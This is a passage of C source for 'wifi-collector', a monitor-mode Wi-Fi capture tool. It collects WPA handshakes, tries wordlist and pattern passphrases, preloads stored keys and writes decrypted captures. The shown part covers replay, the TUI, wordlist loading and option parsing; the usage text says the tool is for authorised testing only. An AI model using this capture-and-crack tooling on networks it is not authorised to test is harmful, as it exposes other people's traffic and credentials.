        if (n<0){ if(errno==EINTR||errno==EAGAIN||errno==EWOULDBLOCK) continue; break; }
        if (n==0) continue;
        out_linktype = arphrd_to_dlt(from.sll_hatype);
        struct timespec ts; clock_gettime(CLOCK_REALTIME,&ts);
        ring_push(buf,(uint32_t)n,out_linktype,(uint64_t)ts.tv_sec,(uint64_t)(ts.tv_nsec/1000),0);
    }
    close(fd);
done:;
#else
    log_add("live capture not supported on this platform");
    g_quit=1;
#endif
    pthread_mutex_lock(&r_lock); capture_done=1; pthread_cond_broadcast(&r_ne); pthread_mutex_unlock(&r_lock);
    return NULL;
}

/* minimal classic-pcap replay (for testing the pipeline offline) */
/* Pace a frame against the previous one, honouring --speed. */
static void replay_pace(uint64_t s, uint64_t fr, uint64_t *ps, uint64_t *pf, int *first)
{
    if (opt.replay_speed>0 && !*first) {
        long us=((long)s-(long)*ps)*1000000 + ((long)fr-(long)*pf);
        if (us>0){ long sp=(long)opt.replay_speed; struct timespec t={us/1000000/sp, (us%1000000)*1000/sp}; nanosleep(&t,NULL); }
    }
    *ps=s; *pf=fr; *first=0;
}

/* Replay a pcapng file: walk blocks, tracking the per-interface linktype table
 * so each packet is emitted with its own link type (e.g. a mergecap of mixed
 * PPI + radiotap captures, which can only be stored as pcapng). */
static void replay_pcapng(FILE *f)
{
    int ng_lt[256]; int nif=0, first_lt=0;
    uint8_t hdr[8]; static uint8_t blk[262144];
    uint64_t ps=0, pf=0; int first=1;
    rewind(f);
    while (!g_quit && fread(hdr,1,8,f)==8) {
        uint32_t btype=rd32le(hdr), blen=rd32le(hdr+4);
        if (blen<12) break;
        uint32_t body=blen-8;                 /* block body incl. trailing length */
        if (body>sizeof(blk)){ if(fseek(f,body,SEEK_CUR)) break; continue; }
        if (fread(blk,1,body,f)!=body) break;
        if (btype==0x0a0d0d0a) {              /* SHB: section reset + endianness */
            if (rd32le(blk)!=0x1a2b3c4du) { log_add("big-endian pcapng not supported"); g_quit=1; break; }
            nif=0;                            /* new section: interface ids restart */
        } else if (btype==0x00000001) {       /* IDB: linktype in first 2 bytes */
            if (nif<256){ ng_lt[nif]=rd16le(blk); if(!first_lt){out_linktype=ng_lt[nif];first_lt=1;} nif++; }
        } else if (btype==0x00000006) {       /* EPB */
            if (body<20) continue;
            uint32_t ifid=rd32le(blk);
            uint64_t ts=((uint64_t)rd32le(blk+4)<<32)|rd32le(blk+8);
            uint32_t cl=rd32le(blk+12);
            if ((uint64_t)20+cl>body || cl>FRMAX) continue;
            int lt=(ifid<(uint32_t)nif)?ng_lt[ifid]:out_linktype;
            uint64_t s=ts/1000000, fr=ts%1000000;   /* assume 1us resolution */
            replay_pace(s,fr,&ps,&pf,&first);
            ring_push(blk+20,cl,lt,s,fr,1);
        } else if (btype==0x00000003) {       /* SPB */
            if (body<8) continue;
            uint32_t cl=body-8;               /* body minus origlen and trailing len */
            if (cl>FRMAX) continue;
            int lt=(nif>0)?ng_lt[0]:out_linktype;
            ring_push(blk+4,cl,lt,0,0,1);
        }
        /* other block types (NRB, ISB, custom, ...) are skipped */
    }
}

static void *capture_replay(void *arg)
{
    (void)arg;
    FILE *f=fopen(opt.replay,"rb");
    if (!f){ log_add("cannot open %s: %s",opt.replay,strerror(errno)); g_quit=1; goto done; }
    uint8_t gh[24];
    if (fread(gh,1,24,f)!=24){ log_add("short capture header"); fclose(f); g_quit=1; goto done; }
    uint32_t magic=rd32le(gh); int swapped=0, nano=0;
    if (magic==0x0a0d0d0a) {                   /* pcapng */
        log_add("replaying %s (pcapng)", opt.replay);
        replay_pcapng(f);
        fclose(f);
        goto done;
    }
    if (magic==0xa1b2c3d4){} else if(magic==0xa1b23c4d){nano=1;}
    else if(magic==0xd4c3b2a1){swapped=1;} else if(magic==0x4d3cb2a1){swapped=1;nano=1;}
    else { log_add("unrecognised capture (not pcap/pcapng)"); fclose(f); g_quit=1; goto done; }
    int lt = swapped?(int)rd32be(gh+20):(int)rd32le(gh+20);
    out_linktype=lt; (void)nano;
    log_add("replaying %s (linktype %d)", opt.replay, lt);
    uint8_t rh[16], buf[FRMAX];
    uint64_t prev_sec=0, prev_frac=0; int first=1;
    while (!g_quit && fread(rh,1,16,f)==16) {
        uint32_t s,fr,cl;
        if (swapped){s=rd32be(rh);fr=rd32be(rh+4);cl=rd32be(rh+8);}
        else {s=rd32le(rh);fr=rd32le(rh+4);cl=rd32le(rh+8);}
        if (cl>FRMAX){ fseek(f,cl,SEEK_CUR); continue; }
        if (fread(buf,1,cl,f)!=cl) break;
        replay_pace(s,fr,&prev_sec,&prev_frac,&first);
        ring_push(buf,cl,lt,s,fr,1);
    }
    fclose(f);
done:
    pthread_mutex_lock(&r_lock); capture_done=1; pthread_cond_broadcast(&r_ne); pthread_mutex_unlock(&r_lock);
    return NULL;
}

/* ================================================================== */
/* TUI                                                                */
/* ================================================================== */
static struct termios tio_saved; static int tui_active;
static void tui_start(void){ struct termios t; if(tcgetattr(0,&t)==0){tio_saved=t; t.c_lflag&=~(ICANON|ECHO); tcsetattr(0,TCSANOW,&t);} printf("\x1b[?1049h\x1b[?25l"); tui_active=1; }
static void tui_stop(void){ if(!tui_active)return; printf("\x1b[?25h\x1b[?1049l"); fflush(stdout); tcsetattr(0,TCSANOW,&tio_saved); tui_active=0; }

static void fmt_dur(long s,char*o){ long h=s/3600,m=(s/60)%60,ss=s%60; sprintf(o,"%ld:%02ld:%02ld",h,m,ss); }

/* Persistent display order for the AP table, most active first. Kept across
 * renders and nudged with hysteresis so near-tied rows don't strobe: a row only
 * climbs past the one above it once its activity leads by a clear margin (an
 * absolute floor plus a relative share), so the ranking stays put inside a dead
 * band. Call with g_lock held. */
static int tui_order[MAXNET]; static int tui_order_n;
static void tui_reorder(void)
{
    for (int i=tui_order_n;i<n_nets;i++) tui_order[i]=i;   /* append new APs */
    tui_order_n=n_nets;
    for (int pass=0; pass<tui_order_n; pass++) {
        int swapped=0;
        for (int j=0;j+1<tui_order_n;j++) {
            net_t *a=&nets[tui_order[j]], *b=&nets[tui_order[j+1]];
            unsigned long long sa=a->beacons+a->enc_frames, sb=b->beacons+b->enc_frames;
            if (sb > sa + 50 + sa/8) {            /* lead by >~12% and >=50 frames */
                int t=tui_order[j]; tui_order[j]=tui_order[j+1]; tui_order[j+1]=t; swapped=1;
            }
        }
        if (!swapped) break;
    }
}

/* Two BSSIDs belong to the same physical radio if they look like virtual
 * BSSIDs of one multi-SSID AP. Two addressing schemes are common, and both
 * keep the MIDDLE four octets (bytes 1..4) fixed and vary only an end octet:
 *
 *   LSB scheme (IEEE "Multiple BSSID" + most vendors): the OUI is preserved and
 *       the LAST octet varies (the low bits index the SSID); the first octet
 *       may also gain the locally-administered bit on the virtual ones.
 *   MSB scheme (UniFi/Ubiquiti): the lower five octets are fixed and the FIRST
 *       octet varies (stepping it sets the locally-administered bit).
 *
 * So: the four middle octets must match, and the pair must differ in at most
 * one end — either the first octet (ignoring the local-admin bit) matches, or
 * the last octet matches. Matching four middle octets is a 32-bit anchor, so
 * unrelated APs are not grouped. */
static inline int same_radio(const uint8_t a[6], const uint8_t b[6])
{
    if (memcmp(a+1, b+1, 3)) return 0;                 /* bytes 1..3 must match */
    if (a[4] != b[4]) return 0;                        /* byte 4 must match too */
    return ((a[0] & ~0x02) == (b[0] & ~0x02))          /* LSB scheme: octet0 ~=, octet5 free */
        || (a[5] == b[5]);                             /* MSB scheme: octet5 =, octet0 free */
}

/* Resolve the vendor for a radio, seeing through multi-BSSID addressing.
 * A globally-administered BSSID is trusted directly (mode 0). For a locally-
 * administered one we first look for a sibling on the same radio that IS
 * globally administered — that is the real hardware MAC and the authoritative
 * vendor (mode 2) — which is exactly how UniFi-style first-octet VAPs resolve.
 * Failing that we fall back to stripping just the local-admin bit (mode 1), and
 * otherwise give up (mode -1). *base receives the MAC the vendor came from.
 * Caller holds g_lock (reads the nets table). */
static const char *bssid_vendor(const uint8_t b[6], int *mode, uint8_t base[6])
{
    if (base) memcpy(base, b, 6);
    if (!(b[0] & 0x02)) {                         /* globally administered */
        const char *v = oui_vendor(b, NULL);
        if (mode) *mode = v ? 0 : -1;
        return v;
    }
    for (int i = 0; i < n_nets; i++)              /* same-radio hardware sibling */
        if (!(nets[i].bssid[0] & 0x02) && same_radio(nets[i].bssid, b)) {
            const char *sv = oui_vendor(nets[i].bssid, NULL);
            if (sv) { if (mode) *mode = 2; if (base) memcpy(base, nets[i].bssid, 6); return sv; }
        }
    const char *v = oui_vendor(b, NULL);          /* strip just the local bit */
    if (v) { if (mode) *mode = 1; return v; }
    if (mode) *mode = -1;
    return NULL;
}

static void tui_render(void)
{
    struct winsize ws; int rows=24,cols=80;
    if (ioctl(1,TIOCGWINSZ,&ws)==0 && ws.ws_row) { rows=ws.ws_row; cols=ws.ws_col; }
    if (cols>200) cols=200;
    char out[1<<16]; int o=0;
    o+=sprintf(out+o,"\x1b[H");
    long elapsed=(long)(time(NULL)-start_time); char dur[32]; fmt_dur(elapsed,dur);
    unsigned long long cap=atomic_load(&st_captured),drop=atomic_load(&st_dropped),
        dec=atomic_load(&st_decrypted),wr=atomic_load(&st_written),tried=atomic_load(&crack_tried_total);
    double rate = elapsed>0 ? (double)tried/elapsed : 0;

    int curf = atomic_load(&g_cur_freq);
    char chan[40]="";
    if (curf) {
        int cc = freq_to_chan(curf);
        if (cc) snprintf(chan,sizeof(chan),"  ch %d (%d MHz)%s", cc, curf, opt.lock_freq?"":" hop");
        else    snprintf(chan,sizeof(chan),"  %d MHz%s", curf, opt.lock_freq?"":" hop");
    }
    char filt[48]=""; if (opt.n_bssid) snprintf(filt,sizeof(filt)," filtered=%llu",(unsigned long long)atomic_load(&st_filtered));
    o+=sprintf(out+o,"\x1b[1;36m wifi-collector \x1b[0m  src=%s%s  up %s  frames=%llu drop=%llu%s  decrypted=%llu written=%llu\x1b[K\n",
               opt.iface?opt.iface:opt.replay?opt.replay:"-", chan, dur, cap, drop, filt, dec, wr);

    pthread_mutex_lock(&g_lock);
    /* alert banner */
    if (alert_line[0]) {
        int fresh=(time(NULL)-alert_time)<8;
        o+=sprintf(out+o,"%s %s\x1b[0m\x1b[K\n", fresh?"\x1b[1;33;41m":"\x1b[33m", alert_line);
    } else o+=sprintf(out+o,"\x1b[K\n");

    o+=sprintf(out+o,"\x1b[1m crack:\x1b[0m %s   tried=%llu  (%.0f/s)  threads=%d  wordfiles=%d\x1b[K\n",
               atomic_load(&crack_running)?"running":"idle", tried, rate, opt.threads, g_nwordfiles);

    int mesh_lines = 0;
    if (opt.coordinator) {
        char line[512]; int p=0;
        p+=snprintf(line+p,sizeof(line)-p,"\x1b[1m mesh:\x1b[0m %d ESP online", g_nesp);
        if (g_esp_chans[0]) p+=snprintf(line+p,sizeof(line)-p," [chans %s]", g_esp_chans);
        for (int i=0;i<g_nesp && p<(int)sizeof(line)-32;i++)
            p+=snprintf(line+p,sizeof(line)-p,"  %s@ch%d/%s(hs%u)",
                        g_esp[i].mac, g_esp[i].ch, g_esp[i].state[0]?g_esp[i].state:"?", g_esp[i].hs);
        o+=sprintf(out+o," %-.*s\x1b[K\n", cols-1, line); mesh_lines++;
        int pf=atomic_load(&g_prompt_freq);
        if (pf) {
            net_t *pn=net_get(g_prompt_bssid);          /* show the broadcast-confirmed channel */
            int showf=(pn && pn->freq_locked && pn->freq)?pn->freq:pf;
            o+=sprintf(out+o,"\x1b[1;33;41m LOCK collection onto ch %d (%s)?  press [y]es / [n]o \x1b[0m\x1b[K\n",
                       freq_to_chan(showf), g_prompt_ssid[0]?g_prompt_ssid:"<hidden>");
        }
        else    o+=sprintf(out+o,"\x1b[K\n");
        mesh_lines++;
    }

    o+=sprintf(out+o,"\x1b[7m %-17s %-18s %-5s %-6s %-5s %-4s %-3s %8s %8s %8s \x1b[0m\x1b[K\n",
               "BSSID","SSID","CH","FREQ","CIPH","HS","KEY","BEACON","ENC","DEC");
    int oui_on = (oui_tab != NULL);
    int table_rows = rows - 10 - mesh_lines; if (table_rows<2) table_rows=2;
    tui_reorder();

    /* Cluster the activity-ordered rows by radio: whenever we take a row, pull
     * in every later row sharing its low 40 bits, so all SSIDs of one AP sit
     * together. The group keeps the rank of its most-active member, and members
     * stay in activity order within it. One vendor line is printed per group. */
    int disp[MAXNET], ndisp=0; char taken[MAXNET]; memset(taken,0,tui_order_n);
    for (int a=0;a<tui_order_n;a++) {
        if (taken[a]) continue;
        disp[ndisp++]=tui_order[a]; taken[a]=1;
        for (int b=a+1;b<tui_order_n;b++)
            if (!taken[b] && same_radio(nets[tui_order[a]].bssid, nets[tui_order[b]].bssid)) {
                disp[ndisp++]=tui_order[b]; taken[b]=1;
            }
    }

    int tlines=0;
    for (int di=0; di<ndisp && tlines<table_rows; ) {
        /* a group is a maximal run of same-radio rows in disp[] */
        int gstart=di, gend=di;
        while (gend+1<ndisp && same_radio(nets[disp[gstart]].bssid, nets[disp[gend+1]].bssid)) gend++;
        int shown_in_group=0;

        for (int k=gstart; k<=gend && tlines<table_rows; k++) {
            net_t *nt=&nets[disp[k]];
            if (net_off_channel(nt)) continue;           /* --strict-channel: hidden */
            char bs[18],ss[40]; macfmt(nt->bssid,bs); ssidfmt(nt->ssid,nt->ssid_len,ss);
            const char *ci = nt->sae?"SAE":nt->pairwise==4?"CCMP":nt->pairwise==2?"TKIP":"?";
            /* colour codes must sit OUTSIDE the width field, else printf counts the
             * invisible escape bytes toward the column width and misaligns it. */
            const char *kcol, *ktxt;
            if (nt->cracked)              { kcol="\x1b[32m"; ktxt="YES"; }
            else if (nt->crack_exhausted) { kcol="\x1b[31m"; ktxt="NO!"; }
            else if (nt->have_hs)         { kcol="\x1b[33m"; ktxt="..."; }
            else                          { kcol="";         ktxt="-";   }
            /* [n] = channel came from the AP's beacon (authoritative); bare n = a
             * best-effort guess from the frame/tuned frequency. */
            char chs[8]; int ch=freq_to_chan(nt->freq);
            if (ch && nt->freq_locked) snprintf(chs,sizeof(chs),"[%d]",ch);
            else if (ch)               snprintf(chs,sizeof(chs),"%d",ch);
            else                       strcpy(chs,"-");
            char frs[8]; if (nt->freq) snprintf(frs,sizeof(frs),"%d",nt->freq); else strcpy(frs,"-");
            o+=sprintf(out+o," %-17s %-18.18s %-5s %-6s %-5s %-4s %s%-3s\x1b[0m %8llu %8llu %8llu \x1b[K\n",
                       bs, ss[0]?ss:"<hidden>", chs, frs, ci, nt->have_hs?"yes":"-", kcol, ktxt,
                       (unsigned long long)nt->beacons,(unsigned long long)nt->enc_frames,(unsigned long long)nt->dec_frames);
            tlines++; shown_in_group++;
        }

        if (oui_on && shown_in_group>0 && tlines<table_rows) {
            uint8_t base[6]; int mode;
            const char *v = bssid_vendor(nets[disp[gstart]].bssid, &mode, base);
            char suffix[80]="";
            if (shown_in_group>1)
                snprintf(suffix,sizeof(suffix)," \x1b[0m\x1b[2;36m\xC2\xB7 %d SSIDs on one radio (%02x:%02x:%02x:%02x:%02x:%02x)\x1b[0m",
                         shown_in_group, base[0],base[1],base[2],base[3],base[4],base[5]);
            if (v && mode==2)          /* vendor inherited from the primary BSSID */
                o+=sprintf(out+o,"   \x1b[2m\xE2\x86\xB3 %.40s\x1b[0m%s\x1b[K\n", v, suffix);
            else if (v && mode==1)     /* de-randomised by clearing the local bit */
                o+=sprintf(out+o,"   \x1b[2m\xE2\x86\xB3 %.40s\x1b[0m \x1b[33m(locally administered)\x1b[0m%s\x1b[K\n", v, suffix);
            else if (v)                /* direct, globally-administered OUI */
                o+=sprintf(out+o,"   \x1b[2m\xE2\x86\xB3 %.40s\x1b[0m%s\x1b[K\n", v, suffix);
            else if (nets[disp[gstart]].bssid[0] & 0x02)
                o+=sprintf(out+o,"   \x1b[2m\xE2\x86\xB3 locally administered / randomised (%02x:%02x:%02x)\x1b[0m%s\x1b[K\n",
                           nets[disp[gstart]].bssid[0],nets[disp[gstart]].bssid[1],nets[disp[gstart]].bssid[2], suffix);
            else
                o+=sprintf(out+o,"   \x1b[2m\xE2\x86\xB3 unknown vendor (%02x:%02x:%02x)\x1b[0m%s\x1b[K\n",
                           nets[disp[gstart]].bssid[0],nets[disp[gstart]].bssid[1],nets[disp[gstart]].bssid[2], suffix);
            tlines++;
        }
        di=gend+1;
    }
    o+=sprintf(out+o,"\x1b[K\n\x1b[1m recent:\x1b[0m\x1b[K\n");
    int logrows = rows - 10 - mesh_lines - tlines - 2; if (logrows<1) logrows=1; if (logrows>8) logrows=8;
    for (int i=0;i<logrows;i++) {
        int idx = log_head-1-i; if (idx<0) idx+=MAXLOG;
        if (i>=log_count) { o+=sprintf(out+o,"\x1b[K\n"); continue; }
        o+=sprintf(out+o,"  %-.*s\x1b[K\n", cols-4, logbuf[idx]);
    }
    pthread_mutex_unlock(&g_lock);
    o+=sprintf(out+o,"\x1b[K\n\x1b[2m q quit \xC2\xB7 output: %s\x1b[0m\x1b[J", out_path[0]?out_path:"(none yet)");
    (void)!write(1,out,o);
}

/* ================================================================== */
/* setup helpers                                                      */
/* ================================================================== */
static int cmpstr(const void*a,const void*b){return strcmp(*(const char**)a,*(const char**)b);}
/* Format an integer with thousands separators, e.g. 100000 -> "100,000". */
static void commafmt(unsigned long long v, char *out, size_t outsz)
{
    char tmp[32]; int n = snprintf(tmp, sizeof(tmp), "%llu", v);
    int commas = (n - 1) / 3, j = 0;
    for (int i = 0; i < n && (size_t)(j + 2) < outsz; i++) {
        if (i && (n - i) % 3 == 0 && commas-- > 0) out[j++] = ',';
        out[j++] = tmp[i];
    }
    out[j] = 0;
}

/* Count the usable WPA passphrases (8..63 chars, as the cracker filters them)
 * in one wordlist file, so the load message can report a real total. */
static unsigned long long count_passwords(const char *path)
{
    FILE *f=fopen(path,"r"); if(!f) return 0;
    char line[256]; unsigned long long n=0;
    while (fgets(line,sizeof(line),f)) {
        size_t l=strlen(line);
        while (l && (line[l-1]=='\n'||line[l-1]=='\r')) line[--l]=0;
        if (opt.url_decode) { char dbuf[256]; if (wd_url_decode(line,dbuf,sizeof(dbuf))>=0) l=strlen(dbuf); }
        if (l>=8 && l<=63) n++;
    }
    fclose(f);
    return n;
}

static void load_wordfiles(void)
{
    if (!opt.wordlist_dir) return;
    DIR *d=opendir(opt.wordlist_dir);
    if (!d){ log_add("wordlist dir %s: %s",opt.wordlist_dir,strerror(errno)); return; }
    struct dirent *de; int cap=16; g_wordfiles=malloc(sizeof(char*)*cap);
    while ((de=readdir(d))) {
        if (de->d_name[0]=='.') continue;
        char p[4096]; snprintf(p,sizeof(p),"%s/%s",opt.wordlist_dir,de->d_name);
        struct stat stt; if(stat(p,&stt)!=0||!S_ISREG(stt.st_mode)) continue;
        if (g_nwordfiles>=cap){cap*=2;g_wordfiles=realloc(g_wordfiles,sizeof(char*)*cap);}
        g_wordfiles[g_nwordfiles++]=strdup(p);
    }
    closedir(d);
    qsort(g_wordfiles,g_nwordfiles,sizeof(char*),cmpstr);

    unsigned long long npw=0;
    for (int i=0;i<g_nwordfiles;i++) npw += count_passwords(g_wordfiles[i]);
    char npws[32]; commafmt(npw, npws, sizeof(npws));
    log_add("loaded %s password%s from %d wordlist file%s in %s",
            npws, npw==1?"":"s", g_nwordfiles, g_nwordfiles==1?"":"s", opt.wordlist_dir);
}
static void seed_from_store(void)
{
    for (uint32_t i=0;i<store.n_pmk && n_kpmks<512;i++){
        memcpy(kpmks[n_kpmks].ssid,store.pmk[i].ssid,store.pmk[i].ssid_len);
        kpmks[n_kpmks].ssid_len=store.pmk[i].ssid_len;
        memcpy(kpmks[n_kpmks].pmk,store.pmk[i].pmk,32);
        kpmks[n_kpmks].akm=store.pmk[i].akm; n_kpmks++;
    }
    for (uint32_t i=0;i<store.n_ptk;i++) add_ukey(store.ptk[i].bssid,store.ptk[i].sta,store.ptk[i].akm,store.ptk[i].cipher?store.ptk[i].cipher:WD_CIPHER_CCMP,store.ptk[i].tk);
    for (uint32_t i=0;i<store.n_gtk;i++) add_gkey(store.gtk[i].bssid,store.gtk[i].key_idx,store.gtk[i].cipher,store.gtk[i].gtk,store.gtk[i].gtk_len);
    if (store.n_pmk||store.n_ptk) log_add("store: %u PMK, %u PTK, %u GTK preloaded",store.n_pmk,store.n_ptk,store.n_gtk);
}

static void on_sig(int s){ (void)s; g_quit=1;
    pthread_cond_broadcast(&r_ne); pthread_cond_broadcast(&r_nf); pthread_cond_broadcast(&crack_cond); }

static void usage(FILE*o){ fprintf(o,
"wifi-collector - live WLAN collector, handshake alerting, key recovery, TUI\n\n"
"Usage: wifi-collector -i <iface>   [options]     (live monitor-mode capture)\n"
"       wifi-collector -r <pcap>    [options]     (replay a capture, for testing)\n\n"
"  -L, --list-interfaces   show Wi-Fi interfaces and the bands/channels they\n"
"                   support (via nl80211), then exit\n"
"  -i IFACE         monitor-mode interface to capture from (needs CAP_NET_RAW)\n"
"  -c, --channel N  lock to a channel number or frequency in MHz (e.g. -c 36,\n"
"                   -c 5180); default is to hop across all supported channels\n"
"      --band B     scope hopping to a band: 2.4 | 5 | 6 | both (default both)\n"
"      --channels L hop only this set, e.g. --channels 1,6,36,149 (chans or MHz)\n"
"      --dwell MS   per-channel dwell time while hopping (default 250)\n"
"      --smart-dwell  linger longer on busy channels (still visits all of them)\n"
"      --strict-channel  with -c, hide/drop APs whose beacon says they live on a\n"
"                   different channel (adjacent-channel bleed); frames with no\n"
"                   channel info still pass\n"
"  -b, --bssid MAC  only keep frames involving this BSSID (repeatable, or a\n"
"                   comma list); cuts load so target frames aren't dropped\n"
"  -r FILE          replay a classic pcap instead of live capture\n"
"  -W DIR           directory of password wordlist files\n"
"  -w DIR           output directory for decrypted pcaps (default wifi-captures)\n"
"  -o, --raw-out FILE  also save the whole raw (still-encrypted) capture to this\n"
"                   pcap, to decrypt later with `wifi-decrypt`\n"
"  --coordinator DEV   ingest EAPOL/channel/SSID from an ESP sensor mesh on serial\n"
"                   DEV (e.g. /dev/ttyACM0); auto-cracks and can lock onto the\n"
"                   AP's channel (see firmware/)\n"
"      --rotate S   rotate the output pcap every S seconds (default 3600)\n"
"      --patterns-only   only try the built-in common-password patterns\n"
"      --no-patterns     skip the built-in patterns, use wordlists only\n"
"      --url-decode      percent-decode wordlist entries (e.g. 'spud3%%20')\n"
"      --oui PATH   OUI vendor database to resolve BSSID vendors (default: auto-\n"
"                   detect nmap/ieee-data; masks the locally-administered bit)\n"
"      --store PATH / --no-store   shared key store (default ~/.wifi-decrypt/keystore)\n"
"  -j N             cracker threads (default: all cores)\n"
"      --no-tui     plain line log instead of the full-screen TUI\n"
"      --speed X    replay at ~X times the original timing (default: as fast as possible)\n"
"\n"
"The interface is switched to monitor mode automatically and restored on exit\n"
"(needs root / CAP_NET_ADMIN). Run './wifi-collector -L' to find an interface.\n"
"Use only on networks you are authorised to test.\n"); }

int main(int argc, char **argv)
{
    for (int i=1;i<argc;i++){ const char*a=argv[i];
        #define NX() (++i<argc?argv[i]:(fprintf(stderr,"missing arg for %s\n",a),exit(2),(char*)0))
        if(!strcmp(a,"-i")) opt.iface=NX();
        else if(!strcmp(a,"-r")||!strcmp(a,"--replay")) opt.replay=NX();
        else if(!strcmp(a,"-W")||!strcmp(a,"--wordlists")) opt.wordlist_dir=NX();
        else if(!strcmp(a,"-w")||!strcmp(a,"--out")) opt.outdir=NX();
        else if(!strcmp(a,"--rotate")) opt.rotate_secs=atoi(NX());
        else if(!strcmp(a,"--patterns-only")) opt.patterns_only=1;
        else if(!strcmp(a,"--no-patterns")) opt.no_patterns=1;
        else if(!strcmp(a,"--url-decode")||!strcmp(a,"--urldec")) opt.url_decode=1;
        else if(!strcmp(a,"-c")||!strcmp(a,"--channel")) { opt.lock_freq=wifi_chan_to_freq(atoi(NX())); }
        else if(!strcmp(a,"--band")) { const char*b=NX();
            if(!strcmp(b,"2.4")||!strcmp(b,"2")||!strcmp(b,"24")) opt.band=WIFI_BAND_24;
            else if(!strcmp(b,"5")) opt.band=WIFI_BAND_5;
            else if(!strcmp(b,"6")) opt.band=WIFI_BAND_6;
            else if(!strcmp(b,"both")||!strcmp(b,"all")) opt.band=WIFI_BAND_ANY;
            else { fprintf(stderr,"--band expects 2.4|5|6|both\n"); return 2; } }
        else if(!strcmp(a,"--dwell")) opt.dwell_ms=atoi(NX());
        else if(!strcmp(a,"--smart-dwell")) opt.smart_dwell=1;
        else if(!strcmp(a,"--strict-channel")) opt.strict_channel=1;
        else if(!strcmp(a,"-o")||!strcmp(a,"--raw-out")) opt.raw_out=NX();
        else if(!strcmp(a,"-b")||!strcmp(a,"--bssid")) { char tmp[512]; snprintf(tmp,sizeof(tmp),"%s",NX());
            for(char*tok=strtok(tmp,",");tok&&opt.n_bssid<32;tok=strtok(NULL,",")){
                if(parse_mac(tok,opt.bssid[opt.n_bssid])==0) opt.n_bssid++;
                else { fprintf(stderr,"--bssid: bad MAC '%s'\n",tok); return 2; } } }
        else if(!strcmp(a,"--channels")) { char tmp[512]; snprintf(tmp,sizeof(tmp),"%s",NX());
            for(char*tok=strtok(tmp,",");tok&&opt.n_chan<128;tok=strtok(NULL,",")){
                int f=wifi_chan_to_freq(atoi(tok)); if(f) opt.chan_list[opt.n_chan++]=f;
                else { fprintf(stderr,"--channels: bad channel/freq '%s'\n",tok); return 2; } } }
        else if(!strcmp(a,"--coordinator")) opt.coordinator=NX();
        else if(!strcmp(a,"--oui")) opt.oui_path=NX();
        else if(!strcmp(a,"--store")) opt.store_path=NX();
        else if(!strcmp(a,"--no-store")) opt.use_store=0;
        else if(!strcmp(a,"-j")||!strcmp(a,"--threads")) opt.threads=atoi(NX());
        else if(a[0]=='-'&&a[1]=='j'&&a[2]) opt.threads=atoi(a+2);   /* -jN */
        else if(!strcmp(a,"--no-tui")) opt.no_tui=1;
        else if(!strcmp(a,"--speed")) opt.replay_speed=atof(NX());
        else if(!strcmp(a,"-L")||!strcmp(a,"--list-interfaces")) return wifi_list_interfaces()==0?0:1;
        else if(!strcmp(a,"-h")||!strcmp(a,"--help")){ usage(stdout); return 0; }
        else { fprintf(stderr,"unknown/invalid arg: %s\n",a); usage(stderr); return 2; }
        #undef NX
    }
    if (!opt.iface && !opt.replay){ usage(stderr); return 2; }
    if (opt.threads<=0){ long n=sysconf(_SC_NPROCESSORS_ONLN); opt.threads=n>0?(int)n:1; }
    start_time=time(NULL);

    wd_store_init(&store, opt.store_path, opt.use_store);
    wd_store_load(&store);
    if (store.enabled) {
        log_add("key store: %s", store.path);
        /* Monitor mode needs root, so this is usually run via sudo - which means
         * the default store lands in root's home, not the invoking user's. Warn
         * so `wifi-decrypt --crack` (run as that user) isn't pointed elsewhere. */
        const char *su = getenv("SUDO_USER");
        if (!opt.store_path && geteuid() == 0 && su && *su)
            log_add("WARN: sudo - store is root's, not %s's; run wifi-decrypt with sudo, "
                    "or pass both tools --store PATH to share one", su);
    } else {
        log_add("key store: disabled (--no-store)");
    }
    seed_from_store();
    oui_load();
    load_wordfiles();
    if (!opt.wordlist_dir && !opt.patterns_only)
        log_add("no -W wordlist dir: only built-in patterns will be tried");

    signal(SIGINT,on_sig); signal(SIGTERM,on_sig); signal(SIGPIPE,SIG_IGN);

    /* Put the interface into monitor mode ourselves (live capture only), and
     * remember to restore it on exit if it wasn't already in monitor mode. */
    int mon_changed = 0, mon_saved = -1;
    if (opt.iface && !opt.replay) {
        int rc = wifi_enter_monitor(opt.iface, &mon_changed, &mon_saved);
        if (rc != 0)
            log_add("WARN: could not set %s to monitor mode (need root?) - "
                    "capturing as-is", opt.iface);
        else if (mon_changed)
            log_add("set %s to monitor mode (will restore on exit)", opt.iface);
        else
            log_add("%s already in monitor mode", opt.iface);
    }

    if (opt.strict_channel && !opt.lock_freq)
        log_add("WARN: --strict-channel has no effect without -c (a locked channel)");

    for (int i = 0; i < opt.n_bssid; i++) {
        char bs[18]; macfmt(opt.bssid[i], bs);
        log_add("BSSID filter: keeping only %s", bs);
    }

    /* channel: lock to -c, or hop across the (band-scoped) supported channels */
    int do_hop = 0;
    if (opt.iface && !opt.replay) {
        if (opt.lock_freq) {
            int rc = wifi_set_channel(opt.iface, opt.lock_freq);
            if (rc == 0)
                { atomic_store(&g_cur_freq, opt.lock_freq); log_add("locked to %d MHz", opt.lock_freq); }
            else {
                log_add("WARN: could not set channel %d MHz: %s", opt.lock_freq, strerror(rc < 0 ? -rc : rc));
                log_add("  hint: the interface must be in monitor mode and up; try "
                        "`iw dev %s set type monitor` (Realtek adapters often need this)", opt.iface);
            }
        } else if (opt.n_chan > 0) {
            g_hop_n = opt.n_chan < 128 ? opt.n_chan : 128;
            for (int i=0;i<g_hop_n;i++) g_hop_freqs[i]=opt.chan_list[i];
            log_add("hopping %d selected channel(s), %d ms dwell%s", g_hop_n, opt.dwell_ms,
                    opt.smart_dwell?" (smart)":"");
            do_hop = 1;
        } else {
            g_hop_n = wifi_list_freqs(opt.iface, opt.band, g_hop_freqs, 128);
            if (g_hop_n > 0) {
                const char *bn = opt.band==WIFI_BAND_24?"2.4 GHz":opt.band==WIFI_BAND_5?"5 GHz":
                                 opt.band==WIFI_BAND_6?"6 GHz":"all bands";
                log_add("hopping %d channel(s) on %s, %d ms dwell%s", g_hop_n, bn, opt.dwell_ms,
                        opt.smart_dwell?" (smart)":"");
                do_hop = 1;
            } else {
                log_add("WARN: no channels to hop (wrong band? need root?) - capturing on current channel");
            }
        }
    }

    /* threads: 1 capture + 1 processor + N crackers (+ hopper) (+ TUI on main) */
    pthread_t cap_th, proc_th, hop_th, dir_th, *crk=malloc(sizeof(pthread_t)*opt.threads);
    pthread_create(&proc_th,NULL,processor,NULL);
    for (int i=0;i<opt.threads;i++) pthread_create(&crk[i],NULL,crack_worker,NULL);
    pthread_create(&cap_th,NULL, opt.replay?capture_replay:capture_live, NULL);
